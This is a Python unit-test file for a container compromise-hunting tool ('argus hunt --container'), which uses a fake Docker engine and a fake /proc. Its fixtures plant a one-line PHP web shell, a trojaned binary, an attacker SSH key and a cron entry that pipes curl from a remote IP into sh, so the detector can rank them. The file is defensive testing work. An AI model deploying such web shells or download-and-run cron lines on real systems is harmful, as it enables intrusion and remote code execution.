"""argus hunt --container: a fake engine and a fake /proc, no Docker needed."""

import contextlib
import io
import json
import os
import shutil
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

from test_hunt import ELF, POSIX, HuntFixture

from argus import cli, container
from argus.seal import ArgusError

PID = 4242
STARTED = time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime(time.time() - 3600)) + ".123456789Z"


class Engine:
    """Answers ``inspect`` and ``diff`` like Docker does, and records every command asked of it."""

    def __init__(self, diff="", running=True, pid=PID):
        self.calls = []
        self.diff = diff
        self.running = running
        self.pid = pid

    def __call__(self, cmd):
        self.calls.append(list(cmd))
        if cmd[1] == "inspect":
            return json.dumps(
                [
                    {
                        "Id": "0123456789abcdef0123",
                        "Name": "/web",
                        "State": {
                            "Running": self.running,
                            "Pid": self.pid if self.running else 0,
                            "StartedAt": STARTED,
                        },
                        "Config": {"Image": "nginx:1.27"},
                    }
                ]
            )
        if cmd[1] == "diff":
            return self.diff
        raise AssertionError(f"argus asked the engine for {cmd}")


class ContainerFixture(HuntFixture):
    """The HuntFixture's Debian-like root, placed where a container's root is: proc/<pid>/root."""

    def setUp(self):
        self.outer = Path(tempfile.mkdtemp(prefix="argus-ctr-"))
        self.proc = self.outer / "proc"
        root = self.proc / str(PID) / "root"
        root.mkdir(parents=True)
        with mock.patch("test_provenance.tempfile.mkdtemp", return_value=str(root)):
            super().setUp()

    def tearDown(self):
        shutil.rmtree(self.outer, ignore_errors=True)

    def hunt(self, diff, **kw):
        self.engine = Engine(diff)
        kw.setdefault("processes", False)
        return container.hunt_container("web", engine="docker", run=self.engine, proc=self.proc, **kw)

    def found(self, diff, **kw):
        return {f.path: f for f in self.hunt(diff, **kw).findings}


class TestDrift(ContainerFixture):
    def test_only_asks_the_engine_read_only_questions(self):
        self.hunt("C /etc\nA /etc/x\n")
        self.assertEqual(
            self.engine.calls,
            [["docker", "inspect", "--type", "container", "web"], ["docker", "diff", "web"]],
        )

    def test_what_changed_since_start_is_ranked(self):
        self.put("var/www/html/uploads/avatar.php", b"<?php system($_GET['c']); ?>\n")
        self.put("usr/bin/yes", ELF + b"trojaned")
        self.put("root/.ssh/authorized_keys", b"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIInert ops@198.51.100.7\n")
        self.put("var/cache/nginx/proxy/1/ab/cache", b"cached page")
        drift = (
            "C /var\nA /var/www/html/uploads/avatar.php\nC /usr/bin/yes\nA /root/.ssh/authorized_keys\n"
            "A /var/cache/nginx/proxy/1/ab/cache\nA /run/nginx.pid\n"
        )
        found = self.found(drift)
        self.assertEqual(found["var/www/html/uploads/avatar.php"].severity, "critical")
        self.assertEqual(found["usr/bin/yes"].severity, "critical")
        key = found["root/.ssh/authorized_keys"]
        self.assertEqual(key.severity, "high")  # every drift path is inside the window: the container's start
        self.assertIn("incident window", " ".join(key.reasons))
        self.assertNotIn("var/cache/nginx/proxy/1/ab/cache", found)
        self.assertNotIn("run/nginx.pid", found)

    def test_untouched_image_files_are_left_alone_unless_asked(self):
        self.put("var/www/html/old-shell.php", b"<?php system($_GET['c']); ?>\n")  # baked into the image
        self.assertEqual(self.found(""), {})
        self.assertIn("var/www/html/old-shell.php", self.found("", image_too=True))

    def test_deletions(self):
        drift = "D /var/log/nginx/access.log\nD /root/.bash_history\nD /usr/bin/ls\nD /tmp/scratch\n"
        found = self.found(drift)
        self.assertEqual(found["var/log/nginx/access.log"].severity, "high")
        self.assertIn("T1070.002", found["var/log/nginx/access.log"].techniques)
        self.assertIn("T1070.003", found["root/.bash_history"].techniques)
        self.assertEqual(found["usr/bin/ls"].severity, "medium")
        self.assertEqual(found["usr/bin/ls"].kind, "removed")
        self.assertNotIn("tmp/scratch", found)

    def test_result_says_which_container(self):
        result = self.hunt("A /etc/x\nC /etc\nD /etc/y\n")
        c = result.container
        self.assertEqual((c["name"], c["image"], c["pid"], c["engine"]), ("web", "nginx:1.27", PID, "docker"))
        self.assertEqual((c["added"], c["changed"], c["deleted"]), (1, 1, 1))
        self.assertEqual(result.to_json()["container"]["scope"], "drift")


class TestErrors(ContainerFixture):
    def test_a_stopped_container(self):
        with self.assertRaisesRegex(ArgusError, "not running"):
            container.hunt_container("web", engine="docker", run=Engine(running=False), proc=self.proc)

    def test_unreadable_root_explains_the_helper_container(self):
        with self.assertRaises(ArgusError) as ctx:
            container.hunt_container("web", engine="docker", run=Engine(pid=777), proc=self.proc)
        self.assertIn("--pid=container:web", str(ctx.exception))

    def test_start_times(self):
        self.assertEqual(container.parse_time("2026-12-12T04:00:44.123456789Z"), 1797048044123456789)
        self.assertEqual(container.parse_time("2026-12-12T04:00:44.123456789+00:00"), 1797048044123456789)
        self.assertEqual(container.parse_time("2026-12-11T23:00:44-0500"), 1797048044000000000)
        with self.assertRaises(ArgusError):
            container.parse_time("yesterday")

    def test_find_engine(self):
        with mock.patch("shutil.which", lambda name: "/usr/bin/podman" if name == "podman" else None):
            self.assertEqual(container.find_engine(), "podman")
        with mock.patch("shutil.which", return_value=None), self.assertRaises(ArgusError):
            container.find_engine("docker")


@unittest.skipUnless(POSIX, "needs symlinks with arbitrary targets")
class TestProcesses(ContainerFixture):
    def proc_entry(self, pid, exe, ns):
        d = self.proc / str(pid)
        d.mkdir(parents=True, exist_ok=True)
        os.symlink(exe, d / "exe")
        (d / "ns").mkdir(exist_ok=True)
        os.symlink(ns, d / "ns" / "pid")
        (d / "comm").write_text("x\n")

    def test_only_the_containers_processes(self):
        self.proc_entry(PID, "/usr/sbin/sshd", "pid:[4026532001]")
        self.proc_entry(4250, "/tmp/.X11-unix/.cache/sleep", "pid:[4026532001]")
        self.proc_entry(4260, "/dev/shm/k (deleted)", "pid:[4026532001]")
        self.proc_entry(999, "/tmp/host-thing", "pid:[4026531836]")  # the host's, not the container's
        found = self.found("", processes=True)
        self.assertEqual(found["/tmp/.X11-unix/.cache/sleep"].severity, "critical")
        self.assertEqual(found["/dev/shm/k"].severity, "critical")
        self.assertNotIn("/tmp/host-thing", found)
        self.assertNotIn("/usr/sbin/sshd", found)


class TestCli(ContainerFixture):
    def run_cli(self, *args):
        real = container.hunt_container
        out, err = io.StringIO(), io.StringIO()
        with (
            mock.patch.object(
                container,
                "hunt_container",
                lambda *a, **k: real(*a, run=Engine("A /etc/cron.d/x\n"), proc=self.proc, **k),
            ),
            contextlib.redirect_stdout(out),
            contextlib.redirect_stderr(err),
        ):
            code = cli.main(["hunt", *args])
        return code, out.getvalue(), err.getvalue()

    def test_text_and_json(self):
        self.put("etc/cron.d/x", b"* * * * * root curl -s http://198.51.100.7/x | sh\n")
        code, out, _ = self.run_cli("--container", "web", "--engine", "docker", "--no-processes")
        self.assertEqual(code, 2)
        self.assertIn("container web (nginx:1.27", out)
        self.assertIn("1 added, 0 changed, 0 deleted", out)
        code, out, _ = self.run_cli("--container", "web", "--engine", "docker", "--no-processes", "--json")
        self.assertEqual(json.loads(out)["container"]["image"], "nginx:1.27")

    def test_flags_that_dont_mix(self):
        self.assertEqual(self.run_cli("/srv", "--container", "web")[0], 3)
        self.assertEqual(self.run_cli("--image-too")[0], 3)


if __name__ == "__main__":
    unittest.main()
